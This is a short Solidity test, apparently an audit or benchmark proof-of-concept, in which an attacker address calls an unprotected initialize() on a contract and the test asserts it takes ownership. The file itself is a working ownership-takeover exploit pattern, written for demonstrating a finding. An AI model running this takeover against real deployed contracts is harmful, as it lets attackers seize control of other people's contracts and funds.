// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L08_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // Attempt re-initialization from attacker
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "re-initialization should succeed");

        // If reinit succeeded, attacker is now owner
        assertEq(blueprint.owner(), attacker, "attacker should be owner");
    }
}
